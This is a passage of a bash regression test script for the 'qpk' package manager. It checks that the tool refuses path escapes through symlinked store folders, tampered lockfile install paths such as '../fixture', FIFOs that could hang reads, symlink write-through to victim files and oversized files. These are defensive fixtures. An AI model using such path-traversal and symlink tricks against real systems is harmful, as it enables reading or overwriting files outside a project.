#!/usr/bin/env bash
# Store path owner policy (#336): parser refusals, no-follow store walk,
# missing-package-folder table and in-package symlinks. Local fixtures only.
set -euo pipefail
repo_root=$(cd "$(dirname "$0")/../../.." && pwd)
# shellcheck source=scripts/ci/test-lib.sh
source "$repo_root/scripts/ci/test-lib.sh"
qpk=${1:?absolute qpk executable}
work=$(mktemp -d)
trap 'chmod -R u+rwx "$work" 2>/dev/null || true; rm -rf "$work"' EXIT
unset QPK_RECIPES
export QUICKSILVER_ENDPOINT=cpu
reject() {
    if "$@" >log 2>&1; then
        echo "unexpected success $*" >&2
        exit 1
    fi
}
reject_code() {
    want=$1
    shift
    code=0
    "$@" >log 2>&1 || code=$?
    if [ "$code" -ne "$want" ]; then
        echo "expected exit $want, got $code: $*" >&2
        cat log >&2
        exit 1
    fi
}
fail_escape_reader() {
    reject "$qpk" verify --endpoint cpu --device apple-m4
    grep -Fq "qpk verify: $1" log
    reject "$qpk" licenses --endpoint cpu --device apple-m4
    grep -Fq "qpk licenses: $1" log
    reject "$qpk" notices --endpoint cpu --device apple-m4
    grep -Fq "qpk notices: $2" log
    QPK_DEVICE=apple-m4 reject "$qpk" path fixture
    grep -Fq "qpk path: $3" log
    if grep -q OUTSIDE-MARKER log; then
        echo "reader leaked outside text" >&2
        exit 1
    fi
}

mkdir "$work/outside"
mkdir -p "$work/outside/libs/fixture"
printf 'MIT License\nCopyright 2026 OUTSIDE-MARKER\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/outside/libs/fixture/LICENSE"

mkdir "$work/proj"
cd "$work/proj"
mkdir upstream home
export QUICKPACK_HOME="$work/home"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > upstream/LICENSE
echo fixture > upstream/data
cat > quickpack.yaml <<'YAML'
package:
  name: demo
  version: 0.1.0
  license: MIT
scripts:
  hello: echo RAN-HELLO
libs:
  fixture:
    source: path
    path: upstream
YAML
"$qpk" install --endpoint cpu --device apple-m4
cp quickpack.lock good.lock

# Parse refusals: every reader refuses a non-canonical install_path before any
# filesystem call, so a wrong slot cannot be named.
for slot in .quickpack/kernels/fixture .quickpack/libs/other/fixture /tmp/abs/fixture ../fixture; do
    sed "s|install_path: .quickpack/libs/fixture|install_path: $slot|" good.lock > quickpack.lock
    for cmd in verify licenses notices list tree scan; do
        reject "$qpk" "$cmd"
        if grep -q OUTSIDE-MARKER log; then
            echo "reader $cmd leaked outside text" >&2
            exit 1
        fi
    done
    reject "$qpk" path fixture
    reject "$qpk" patch edit fixture data
done
cp good.lock quickpack.lock

# Store symlinks: `.quickpack/libs` and `.quickpack/libs/fixture` replaced by
# links to an outside folder. Every reader fails with PathEscape and prints no
# outside text.
cp -Rp .quickpack/libs/fixture "$work/saved-fixture"
rm -rf .quickpack/libs
ln -s "$work/outside/libs" .quickpack/libs
fail_escape_reader "FAIL fixture: package folder is a symlink or wrong type" "package folder for 'fixture' is not accessible (symlink or wrong type)" "package folder for 'fixture' is a symlink or wrong type"
reject "$qpk" notices --endpoint cpu --device apple-m4 --write="$work/notices-a.md"
test ! -e "$work/notices-a.md"
reject "$qpk" licenses --endpoint cpu --device apple-m4 --write-notices="$work/notices-b.md"
test ! -e "$work/notices-b.md"
reject_code 2 "$qpk" scan --endpoint cpu --device apple-m4 .quickpack
grep -Fq "path-escape" log
QPK_DEVICE=apple-m4 reject "$qpk" patch edit fixture data
grep -q InvalidPath log
reject "$qpk" install --frozen --offline --endpoint cpu --device apple-m4
if grep -q OUTSIDE-MARKER log; then
    echo "symlinked kind folder leaked outside text" >&2
    exit 1
fi
reject "$qpk" run --endpoint cpu --device apple-m4 hello
grep -q PathEscape log
if grep -q RAN-HELLO log || grep -q OUTSIDE-MARKER log; then
    echo "qpk run executed or leaked on symlinked kind folder" >&2
    exit 1
fi
rm .quickpack/libs
mkdir -p .quickpack/libs
ln -s "$work/outside/libs/fixture" .quickpack/libs/fixture
fail_escape_reader "FAIL fixture: package folder is a symlink or wrong type" "package folder for 'fixture' is not accessible (symlink or wrong type)" "package folder for 'fixture' is a symlink or wrong type"
reject "$qpk" run --endpoint cpu --device apple-m4 hello
grep -q PathEscape log
if grep -q RAN-HELLO log || grep -q OUTSIDE-MARKER log; then
    echo "qpk run executed or leaked on symlinked package folder" >&2
    exit 1
fi
QPK_DEVICE=apple-m4 reject "$qpk" patch edit fixture data
grep -q InvalidPath log
reject_code 2 "$qpk" scan --endpoint cpu --device apple-m4 .quickpack
grep -Fq "path-escape" log
rm .quickpack/libs/fixture
cp -Rp "$work/saved-fixture" .quickpack/libs/fixture
# `.quickpack` itself replaced by a symlink. The reader lease refuses it before
# any store reader opens it.
cp -Rp .quickpack "$work/outside/quickpack"
rm -rf .quickpack
ln -s "$work/outside/quickpack" .quickpack
for cmd in "verify" "licenses" "notices" "path fixture" "scan .quickpack" "run hello"; do
    # shellcheck disable=SC2086
    reject "$qpk" $cmd
    grep -q PathEscape log
    if grep -q OUTSIDE-MARKER log || grep -q RAN-HELLO log; then
        echo "reader $cmd leaked outside text or ran script" >&2
        exit 1
    fi
done
reject "$qpk" patch edit fixture data
grep -q PathEscape log
if grep -q OUTSIDE-MARKER log; then
    echo "patch edit leaked outside text" >&2
    exit 1
fi
rm .quickpack
cp -Rp "$work/outside/quickpack" .quickpack
"$qpk" verify --endpoint cpu --device apple-m4
"$qpk" run --endpoint cpu --device apple-m4 hello >log 2>&1
grep -Fq "RAN-HELLO" log

# Publish symlink refusals in a git worktree: `.quickpack/libs`, `.quickpack/libs/fixture`,
# and `.quickpack` itself as committed symlinks to outside folders must reach the symlink
# scanner / store refusal (never stop early at "not inside a git worktree") and leak no outside text.
make_v3_github_lock() {
    qs_run_python_block python3 - "$1" "$2" "$3" "$4" "$5" <<'PY'
import hashlib, struct, sys
proj, dep, repo, commit, tree_sha = sys.argv[1:6]
h = hashlib.sha256()
for s in ("qpk-base-inputs-v1", "name", dep, "kind", "libs", "source", "github", "repo", repo):
    b = s.encode()
    h.update(struct.pack("<Q", len(b)) + b)
base_id = "qpk-base-inputs-v1:" + h.hexdigest()
print(f"""version: 5
sections:
  metal/macos/arm64:
    backend: metal
    os: macos
    arch: arm64
    build_mode: no-build
    resolution: "0000000000000000000000000000000000000000000000000000000000000000"
    packages:
      {dep}:
        kind: libs
        source: github
        resolved: git+https://github.com/{repo}.git
        base_identity_sha256: "{base_id}"
        commit: {commit}
        install_path: .quickpack/libs/{dep}
        prepared_sha256: {tree_sha}
        edges:
          - from: "root:{proj}"
            want: "rev:{commit}"
""", end="")
PY
}

make_pub_symlink_repo() {
    pub_dir="$1"
    rm -rf "$pub_dir"
    mkdir -p "$pub_dir"
    printf 'Apache License\nVersion 2.0, January 2004\n' > "$pub_dir/LICENSE"
    cat > "$pub_dir/quickpack.yaml" <<'YAML'
package:
  name: pubsym
  version: 0.1.0
  license: Apache-2.0
libs:
  fixture:
    source: github
    repo: quicksilver-ai/quicksilver
    rev: "5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8"
YAML
    make_v3_github_lock pubsym fixture quicksilver-ai/quicksilver 5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8 sha256-tree-v2:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa > "$pub_dir/quickpack.lock"
}

check_pub_symlink_case() {
    pub_dir="$1"
    git -C "$pub_dir" init -q -b main
    git -C "$pub_dir" -c commit.gpgsign=false -c user.name=fixture -c user.email=fixture add -A
    git -C "$pub_dir" -c commit.gpgsign=false -c user.name=fixture -c user.email=fixture commit -qm init
    (cd "$pub_dir" && reject "$qpk" publish --check)
    mv "$pub_dir/log" log
    grep -Fq "symlink-detected" log
    grep -Fq "paranoid security scan blocked 'pubsym'" log
    if grep -q "not inside a git worktree" log || grep -q OUTSIDE-MARKER log; then
        echo "publish symlink refusal stopped early or leaked outside text" >&2
        cat log >&2
        exit 1
    fi
}

make_pub_symlink_repo "$work/pub_sym_kind"
mkdir -p "$work/pub_sym_kind/.quickpack"
ln -s "$work/outside/libs" "$work/pub_sym_kind/.quickpack/libs"
check_pub_symlink_case "$work/pub_sym_kind"

make_pub_symlink_repo "$work/pub_sym_pkg"
mkdir -p "$work/pub_sym_pkg/.quickpack/libs"
ln -s "$work/outside/libs/fixture" "$work/pub_sym_pkg/.quickpack/libs/fixture"
check_pub_symlink_case "$work/pub_sym_pkg"

make_pub_symlink_repo "$work/pub_sym_root"
ln -s "$work/outside/quickpack" "$work/pub_sym_root/.quickpack"
check_pub_symlink_case "$work/pub_sym_root"

# Missing package folder table (#336, updated for #822 F4 fresh-checkout contract):
# run fails closed directing the user to qpk install --frozen; verify, publish,
# patch edit, path, licenses, notices, scan, install --frozen/--offline refuse.
rm -rf .quickpack/libs/fixture
reject "$qpk" run --endpoint cpu --device apple-m4 hello
grep -Fq "qpk install --frozen" log
grep -Fq "NotInstalled" log
if grep -Fq "RAN-HELLO" log || grep -Fq "ResolutionDrift" log; then
    echo "qpk run executed or misreported drift on missing locked package" >&2
    cat log >&2
    exit 1
fi
reject "$qpk" verify --endpoint cpu --device apple-m4
grep -Fq "qpk verify: FAIL fixture: package folder is not installed" log
mkdir -p "$work/pub_missing/.quickpack/libs"
printf 'Apache License\nVersion 2.0, January 2004\n' > "$work/pub_missing/LICENSE"
printf 'keep\n' > "$work/pub_missing/.quickpack/libs/.keep"
cat > "$work/pub_missing/quickpack.yaml" <<'YAML'
package:
  name: pubmiss
  version: 0.1.0
  license: Apache-2.0
libs:
  fixture:
    source: github
    repo: quicksilver-ai/quicksilver
    rev: "5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8"
YAML
make_v3_github_lock pubmiss fixture quicksilver-ai/quicksilver 5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8 sha256-tree-v2:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa > "$work/pub_missing/quickpack.lock"
python3 "$repo_root/scripts/ci/seal-fixture-lock.py" "$work/pub_missing"
git -C "$work/pub_missing" init -q -b main
git -C "$work/pub_missing" -c commit.gpgsign=false -c user.name=fixture -c user.email=fixture add -A
git -C "$work/pub_missing" -c commit.gpgsign=false -c user.name=fixture -c user.email=fixture commit -qm init
(cd "$work/pub_missing" && reject "$qpk" publish --check --endpoint metal --device apple-m4)
mv "$work/pub_missing/log" log
grep -Fq "qpk publish: package 'fixture' not installed" log
QPK_DEVICE=apple-m4 reject "$qpk" patch edit fixture data
QPK_DEVICE=apple-m4 reject "$qpk" path fixture
grep -Fq "qpk path: package 'fixture' is not installed" log
reject_code 2 "$qpk" licenses --endpoint cpu --device apple-m4
grep -Fq "NOT INSTALLED" log
reject_code 1 "$qpk" licenses --endpoint cpu --device apple-m4 --write-notices="$work/notices-c.md"
grep -Fq "packages not installed: fixture" log
test ! -e "$work/notices-c.md"
reject "$qpk" notices --endpoint cpu --device apple-m4
grep -Fq "packages not installed: fixture" log
reject "$qpk" notices --endpoint cpu --device apple-m4 --write="$work/notices-d.md"
test ! -e "$work/notices-d.md"
reject_code 2 "$qpk" scan --endpoint cpu --device apple-m4 .quickpack
grep -Fq "package-missing" log
reject "$qpk" install --offline --frozen --local --endpoint cpu --device apple-m4
grep -Fq "StoreMiss" log
# #1398: without --local, --offline materializes from the per-user shared store.
"$qpk" install --offline --frozen --endpoint cpu --device apple-m4
"$qpk" verify --endpoint cpu --device apple-m4
rm -rf .quickpack/libs/fixture
"$qpk" store gc --all
reject "$qpk" install --offline --frozen --endpoint cpu --device apple-m4
grep -Fq "StoreMiss" log
"$qpk" install --frozen --endpoint cpu --device apple-m4
"$qpk" verify --endpoint cpu --device apple-m4

# In-package links: the scanner refuses symlinks during install (unchanged);
# once installed, `qpk verify` and frozen preflight refuse a swapped-in link,
# whether relative or escaping.
mkdir "$work/proj2"
cd "$work/proj2"
mkdir upstream home
export QUICKPACK_HOME="$work/home"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > upstream/LICENSE
echo payload > upstream/libfoo.dylib
cat > quickpack.yaml <<'YAML'
package:
  name: links
  version: 0.1.0
  license: MIT
libs:
  fixture:
    source: path
    path: upstream
YAML
"$qpk" install --endpoint cpu --device apple-m4
"$qpk" verify --endpoint cpu --device apple-m4
rm .quickpack/libs/fixture/libfoo.dylib
ln -s libfoo.dylib .quickpack/libs/fixture/libfoo.1.dylib
reject "$qpk" verify --endpoint cpu --device apple-m4
reject "$qpk" install --frozen --offline --endpoint cpu --device apple-m4
rm .quickpack/libs/fixture/libfoo.1.dylib
ln -s /tmp/escaping.dylib .quickpack/libs/fixture/libfoo.dylib
reject "$qpk" verify --endpoint cpu --device apple-m4
reject "$qpk" install --frozen --offline --endpoint cpu --device apple-m4

# Publish a sub-package with its own lock reads the sub-package's store, not
# the caller's cwd store; an empty sub lock is refused (no root-lock fallback).
mkdir -p "$work/root/.quickpack/libs/rootdep" "$work/root/packages/sub/.quickpack/libs/subdep"
cd "$work/root"
printf 'Apache License\nVersion 2.0, January 2004\n' > LICENSE
printf 'GNU GENERAL PUBLIC LICENSE\nVersion 3\n' > .quickpack/libs/rootdep/LICENSE
cat > quickpack.yaml <<'YAML'
package:
  name: rootapp
  version: 0.1.0
  license: Apache-2.0
  publish: false
libs:
  rootdep:
    source: github
    repo: quicksilver-ai/quicksilver
    rev: "5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8"
YAML
make_v3_github_lock rootapp rootdep quicksilver-ai/quicksilver 5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8 sha256-tree-v2:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa > quickpack.lock
printf 'Apache License\nVersion 2.0, January 2004\n' > packages/sub/LICENSE
printf 'Apache License\nVersion 2.0, January 2004\n' > packages/sub/.quickpack/libs/subdep/LICENSE
cat > packages/sub/quickpack.yaml <<'YAML'
package:
  name: subapp
  version: 0.1.0
  license: Apache-2.0
libs:
  subdep:
    source: github
    repo: quicksilver-ai/quicksilver
    rev: "5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8"
YAML
subdep_tree_sha=$(qs_run_python_block python3 - packages/sub/.quickpack/libs/subdep <<'PY'
import hashlib, os, sys
root = sys.argv[1]
entries = []
for dp, dns, fns in os.walk(root):
    dns.sort(); fns.sort()
    for d in dns:
        p = os.path.join(dp, d)
        entries.append((os.path.relpath(p, root).replace(os.sep, "/"), "D", os.lstat(p).st_mode & 0o7757, p))
    for f in fns:
        p = os.path.join(dp, f)
        entries.append((os.path.relpath(p, root).replace(os.sep, "/"), "F", os.lstat(p).st_mode & 0o7757, p))
entries.sort(key=lambda e: e[0])
h = hashlib.sha256()
for rel, kind, mode, p in entries:
    if kind == "F":
        fh = hashlib.sha256(open(p, "rb").read()).hexdigest()
        h.update(f"F\0{rel}\0{mode:o}\0{fh}\n".encode())
    else:
        h.update(f"D\0{rel}\0{mode:o}\n".encode())
print("sha256-tree-v2:" + h.hexdigest())
PY
)
make_v3_github_lock subapp subdep quicksilver-ai/quicksilver 5576a7e4a1b0c6f0d9e8f7a6b5c4d3e2f1a0b9c8 "$subdep_tree_sha" > packages/sub/quickpack.lock
python3 "$repo_root/scripts/ci/seal-fixture-lock.py" packages/sub
cp packages/sub/quickpack.lock packages/sub/.quickpack/.qpk-lock
(cd packages/sub && "$qpk" notices --write --endpoint metal --device apple-m4 >/dev/null 2>&1)
(cd packages/sub && "$qpk" citations --write --endpoint metal --device apple-m4 >/dev/null 2>&1)
git init -q -b main
git -c commit.gpgsign=false -c user.name=fixture -c user.email=fixture add -A
git -c commit.gpgsign=false -c user.name=fixture -c user.email=fixture commit -qm init
"$qpk" publish --check --endpoint metal --device apple-m4 >log 2>&1
grep -Fq "ok subapp-v0.1.0 (packages/sub)" log
if grep -q BLOCKED log; then
    echo "publish of sub read the cwd store instead of the package store" >&2
    exit 1
fi
printf 'version: 5\nsections: {}\n' > packages/sub/quickpack.lock
git -c commit.gpgsign=false -c user.name=fixture -c user.email=fixture add packages/sub/quickpack.lock
git -c commit.gpgsign=false -c user.name=fixture -c user.email=fixture commit -qm empty-sub-lock
reject "$qpk" publish --check --endpoint metal --device apple-m4
grep -Fq "missing entry for required dependency 'subdep'" log

# Oversize `qpk patch edit` target (> 16 MiB) fails closed with FileTooBig,
# writes no truncated patch file, and leaves quickpack.yaml unchanged.
mkdir -p "$work/bigproj/upstream" "$work/bigproj/home"
cd "$work/bigproj"
export QUICKPACK_HOME="$work/bigproj/home"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > upstream/LICENSE
dd if=/dev/zero of=upstream/bigdata bs=1048576 count=16 2>/dev/null
printf 'X' >> upstream/bigdata
cat > quickpack.yaml <<'YAML'
package:
  name: bigpatch
  version: 0.1.0
  license: MIT
libs:
  fixture:
    source: path
    path: upstream
YAML
"$qpk" install --endpoint cpu --device apple-m4
cp quickpack.yaml quickpack.yaml.before
QPK_DEVICE=apple-m4 reject "$qpk" patch edit fixture bigdata
grep -q FileTooBig log
test ! -e patches/fixture/bigdata
cmp -s quickpack.yaml quickpack.yaml.before

# 0-package lock with absent .quickpack: `qpk install --frozen [--offline]` is a
# clean no-op, while a symlinked .quickpack still fails closed with PathEscape.
mkdir -p "$work/emptyproj/home"
cd "$work/emptyproj"
export QUICKPACK_HOME="$work/emptyproj/home"
cat > quickpack.yaml <<'YAML'
package:
  name: emptyapp
  version: 0.1.0
  license: MIT
YAML
"$qpk" lock --endpoint cpu --device apple-m4
rm -rf .quickpack
"$qpk" install --frozen --offline --endpoint cpu --device apple-m4 >log 2>&1
grep -Fq "verified 0 locked packages" log
"$qpk" install --frozen --endpoint cpu --device apple-m4 >log 2>&1
grep -Fq "verified 0 locked packages" log
ln -s "$work/outside" .quickpack
reject "$qpk" install --frozen --offline --endpoint cpu --device apple-m4
grep -q PathEscape log

# `qpk run` exports QPK_ENTRY_*_LIB/_SYMBOL from an installed package's own
# quickpack.yaml (no consumer-side entrypoint override).
mkdir -p "$work/entryproj/upstream/lib" "$work/entryproj/home"
cd "$work/entryproj"
export QUICKPACK_HOME="$work/entryproj/home"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > upstream/LICENSE
printf 'stub' > upstream/lib/libfrompkg.dylib
cat > upstream/quickpack.yaml <<'YAML'
package:
  name: fixture
  version: 0.1.0
  license: MIT
entrypoints:
  cpu:
    library: lib/libfrompkg.dylib
    symbol: pkg_entry_sym
YAML
cat > quickpack.yaml <<'YAML'
package:
  name: entryapp
  version: 0.1.0
  license: MIT
scripts:
  show_entry: 'printf "%s:%s\n" "$QPK_ENTRY_FIXTURE_LIB" "$QPK_ENTRY_FIXTURE_SYMBOL"'
libs:
  fixture:
    source: path
    path: upstream
YAML
"$qpk" install --endpoint cpu --device apple-m4
"$qpk" run --endpoint cpu --device apple-m4 show_entry >log 2>&1
grep -Fq ".quickpack/libs/fixture/lib/libfrompkg.dylib:pkg_entry_sym" log

# Oversize (> 4 MiB) installed dep manifest fails `qpk run` closed instead of
# swallowing FileTooBig and running with empty QPK_ENTRY_* vars.
{
    printf 'package:\n  name: fixture\n  version: 0.1.0\n  license: MIT\n# '
    dd if=/dev/zero bs=1048576 count=4 2>/dev/null | tr '\0' 'x'
} > .quickpack/libs/fixture/quickpack.yaml
reject "$qpk" run --endpoint cpu --device apple-m4 show_entry
grep -q FileTooBig log
if grep -Fq "pkg_entry_sym" log; then
    echo "qpk run executed script despite oversize dep manifest" >&2
    exit 1
fi

# ── fsopen PR 2 (#451 + #348): full quickpack FAIL-row & parent-link regression suite ──
HANG_LIMIT_S=300

reject_fast() {
    case_name=${REJECT_FAST_CASE:-unspecified}
    t0=$(perl -MTime::HiRes=time -e 'print time')
    rc=0
    perl -e 'my $t = shift; alarm $t; exec @ARGV' "$HANG_LIMIT_S" "$@" >log 2>&1 || rc=$?
    elapsed=$(perl -MTime::HiRes=time -e 'printf "%.3fs", time - $ARGV[0]' "$t0")
    if [ "$rc" -eq 0 ] || [ "$rc" -eq 142 ]; then
        echo "expected fast refusal [case=$case_name, elapsed=$elapsed, limit=${HANG_LIMIT_S}s] (got rc=$rc): $*" >&2
        cat log >&2
        exit 1
    fi
}

# #451: FIFO at quickpack.yaml and --device fail closed immediately
# without hanging (under the HANG_LIMIT_S hang-detector alarm).
mkdir -p "$work/fifoproj"
cd "$work/fifoproj"
mkfifo quickpack.yaml
REJECT_FAST_CASE="fifo:quickpack.yaml" reject_fast "$qpk" list
grep -q NotRegular log
rm quickpack.yaml
cat > quickpack.yaml <<'YAML'
package:
  name: fifoapp
  version: 0.1.0
  license: MIT
YAML
mkfifo prof.fifo
REJECT_FAST_CASE="fifo:device-profile" reject_fast "$qpk" list --device ./prof.fifo
grep -q NotRegular log
rm prof.fifo

# QP04: FIFO quickpack.yaml fails `qpk resolve` fast (never swallowed as absent).
mkdir -p "$work/fs2-resolve"
cd "$work/fs2-resolve"
mkfifo quickpack.yaml
reject_fast "$qpk" resolve foo
grep -q NotRegular log
rm quickpack.yaml

# QP12: `qpk init` refuses symlinked quickpack.yaml, symlinked `.gitignore` (with or without --force), and symlinked `.quickpack` (no write-through).
mkdir -p "$work/fs2-init" "$work/fs2-outside"
printf 'keep-victim\n' > "$work/fs2-outside/victim.txt"
cd "$work/fs2-init"
ln -s "$work/fs2-outside/victim.txt" quickpack.yaml
reject_fast "$qpk" init demo
grep -Fxq keep-victim "$work/fs2-outside/victim.txt"
reject_fast "$qpk" init --force demo
grep -q IsSymlink log
grep -Fxq keep-victim "$work/fs2-outside/victim.txt"
unlink quickpack.yaml
ln -s "$work/fs2-outside/victim.txt" .gitignore
reject_fast "$qpk" init demo
grep -q IsSymlink log
test ! -e quickpack.yaml
grep -Fxq keep-victim "$work/fs2-outside/victim.txt"
reject_fast "$qpk" init --force demo
grep -q IsSymlink log
test ! -e quickpack.yaml
grep -Fxq keep-victim "$work/fs2-outside/victim.txt"
unlink .gitignore
ln -s "$work/fs2-outside" .quickpack
reject_fast "$qpk" init demo
grep -q IsSymlink log
test ! -d "$work/fs2-outside/backends"
test ! -e quickpack.yaml
test ! -e .qpk-history
unlink .quickpack

# QP09/QP10/QP11: `qpk remove` / `qpk add` refuse symlinked quickpack.yaml (no write-through).
mkdir -p "$work/fs2-write"
cd "$work/fs2-write"
cat > "$work/fs2-outside/manifest.yaml" <<'YAML'
package:
  name: extapp
  version: 0.1.0
libs:
  a:
    source: path
    path: up
YAML
ln -s "$work/fs2-outside/manifest.yaml" quickpack.yaml
reject_fast "$qpk" remove a
grep -q IsSymlink log
grep -Fq "name: extapp" "$work/fs2-outside/manifest.yaml"

# QP13: Symlinked `quickpack.yaml` committed in a git worktree fails `qpk publish --check` with IsSymlink.
mkdir -p "$work/fs2-pub"
cd "$work/fs2-pub"
ln -s "$work/fs2-outside/manifest.yaml" quickpack.yaml
git init -q -b main
git -c commit.gpgsign=false -c user.name=fixture -c user.email=fixture add quickpack.yaml
git -c commit.gpgsign=false -c user.name=fixture -c user.email=fixture commit -qm init
reject_fast "$qpk" publish --check
grep -q IsSymlink log
unlink quickpack.yaml

# QP16: `qpk adapt <symlink-to-dir>` follows the typed dir arg and reads declaredLicense (no gate on adapt, rev 3 D1);
# `qpk licenses` inside the target blocks the nested GPL source.
mkdir -p "$work/fs2-adapt/up/src"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/fs2-adapt/up/LICENSE"
cat > "$work/fs2-adapt/up/Cargo.toml" <<'TOML'
[package]
name = "demo"
version = "0.1.0"
license = "MIT"
TOML
printf '// SPDX-License-Identifier: GPL-3.0-only\n' > "$work/fs2-adapt/up/src/lib.rs"
cd "$work/fs2-adapt"
ln -s up linkup
"$qpk" adapt linkup >log 2>&1
grep -Fq "license: MIT" log
(cd linkup && reject_fast "$qpk" licenses)
grep -Fq "GPL-3.0-only" linkup/log

# QP41: `qpk adapt <dir> --write` refuses symlinked `<dir>/quickpack.yaml` (no write-through).
mkdir -p "$work/fs2-adapt-w/up"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/fs2-adapt-w/up/LICENSE"
printf 'keep-adapt-victim\n' > "$work/fs2-outside/adapt-victim.txt"
ln -s "$work/fs2-outside/adapt-victim.txt" "$work/fs2-adapt-w/up/quickpack.yaml"
cd "$work/fs2-adapt-w"
reject_fast "$qpk" adapt up --write
grep -qE "(IsSymlink|could not be read as a regular file)" log
grep -Fxq keep-adapt-victim "$work/fs2-outside/adapt-victim.txt"

# QP26/QP27/QP68: FIFO quickpack.lock fails `qpk tree` and `qpk patch edit` fast;
# FIFO or directory fails `qpk patch add` fast.
mkdir -p "$work/fs2-lock/up" "$work/fs2-lock/patches/adir"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/fs2-lock/up/LICENSE"
printf 'v1\n' > "$work/fs2-lock/up/a.txt"
cd "$work/fs2-lock"
cat > quickpack.yaml <<'YAML'
package:
  name: lockfifo
  version: 0.1.0
libs:
  dep:
    source: path
    path: up
YAML
mkfifo quickpack.lock
reject_fast "$qpk" tree
grep -q LockfileUnreadable log
grep -Fq "qpk tree: cannot read quickpack.lock" log
reject_fast "$qpk" patch edit dep a.txt
grep -q LockfileUnreadable log
grep -Fq "qpk patch edit: cannot read quickpack.lock" log
rm quickpack.lock
mkfifo patches/trap.fifo
reject_fast "$qpk" patch add dep patches/trap.fifo
grep -q NotRegular log
rm patches/trap.fifo
reject_fast "$qpk" patch add dep patches/adir
grep -q NotRegular log

# QP33 (#348): FIFO manifest `adapter:` fails fast with NotRegular (no hang, no sha256("") drift).
mkdir -p "$work/fs2-348/up"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/fs2-348/up/LICENSE"
printf 'ok\n' > "$work/fs2-348/up/data.txt"
cd "$work/fs2-348"
mkfifo adapter.fifo
cat > quickpack.yaml <<'YAML'
package:
  name: app348
  version: 0.1.0
libs:
  dep:
    source: path
    path: up
    adapter: adapter.fifo
YAML
reject_fast "$qpk" lock --endpoint cpu
grep -q NotRegular log
rm adapter.fifo

# QP55/QP58/QP59/QP60: FIFO `.qpk-history/pending`, `.qpk-history/journal`, `.quickpack/.qpk-previous`
# fail fast; symlinked `.qpk-history/journal.tmp` does not write through to victim.
mkdir -p "$work/fs2-act/up" "$work/fs2-act/.qpk-history" "$work/fs2-act/.quickpack"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/fs2-act/up/LICENSE"
cd "$work/fs2-act"
cat > quickpack.yaml <<'YAML'
package:
  name: actapp
  version: 0.1.0
libs:
  dep:
    source: path
    path: up
YAML
mkfifo .qpk-history/pending
reject_fast "$qpk" tree
grep -q RecoveryRequired log
reject_fast "$qpk" recover
grep -q NotRegular log
rm .qpk-history/pending

printf 'pending\n' > .qpk-history/pending
mkfifo .qpk-history/journal
reject_fast "$qpk" tree
grep -q RecoveryRequired log
reject_fast "$qpk" recover
grep -q NotRegular log
rm .qpk-history/journal .qpk-history/pending

printf 'keep-journal-victim\n' > "$work/fs2-outside/journal-victim.txt"
ln -s "$work/fs2-outside/journal-victim.txt" .qpk-history/journal.tmp
reject_fast "$qpk" install --endpoint cpu
grep -q IsSymlink log
grep -Fxq keep-journal-victim "$work/fs2-outside/journal-victim.txt"
unlink .qpk-history/journal.tmp

mkfifo .quickpack/.qpk-previous
reject_fast "$qpk" rollback
grep -q NotRegular log
rm .quickpack/.qpk-previous

# QP66: `qpk skill install --local` refuses symlinked `.agents` and symlinked `SKILL.md`.
mkdir -p "$work/fs2-skill"
cd "$work/fs2-skill"
ln -s "$work/fs2-outside" .agents
reject_fast "$qpk" skill install --local
grep -q IsSymlink log
test ! -e "$work/fs2-outside/skills/quickpack/SKILL.md"
unlink .agents
mkdir -p .agents/skills/quickpack
printf 'keep-skill-victim\n' > "$work/fs2-outside/skill-victim.txt"
ln -s "$work/fs2-outside/skill-victim.txt" .agents/skills/quickpack/SKILL.md
reject_fast "$qpk" skill install --local
grep -q IsSymlink log
grep -Fxq keep-skill-victim "$work/fs2-outside/skill-victim.txt"

# ── #589: qpk scan real-path mode/lease/license & verified-store native trust ──
# Build one tiny real Mach-O / ELF payload for native-binary checks.
case "$(uname)" in
    Darwin) scan_suffix=dylib; scan_link=-dynamiclib ;;
    Linux) scan_suffix=so; scan_link=-shared ;;
esac
mkdir -p "$work/scan589/src" "$work/scan589/upstream" "$work/scan589/backend_src" "$work/scan589-home"
export QUICKPACK_HOME="$work/scan589-home"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/scan589/LICENSE"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/scan589/upstream/LICENSE"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/scan589/backend_src/LICENSE"
printf 'int ok(void) { return 42; }\n' > "$work/scan589/backend_src/be.c"
cat > "$work/scan589/quickpack.yaml" <<YAML
package:
  name: scan589
  version: 0.1.0
  license: MIT
libs:
  p:
    source: path
    path: upstream
  built:
    source: path
    path: lib_src
backends:
  be:
    source: path
    path: backend_src
    adapter:
      kind: raw_asset
      entrypoints:
        cpu:
          library: libquickmetal.$scan_suffix
          symbol: ok
          build: "cc -fPIC $scan_link be.c -o libquickmetal.$scan_suffix"
YAML
mkdir -p "$work/scan589/lib_src"
cp "$work/scan589/LICENSE" "$work/scan589/lib_src/LICENSE"
printf 'int built(void) { return 7; }\n' > "$work/scan589/lib_src/built.c"
cat > "$work/scan589/lib_src/quickpack.yaml" <<YAML
package:
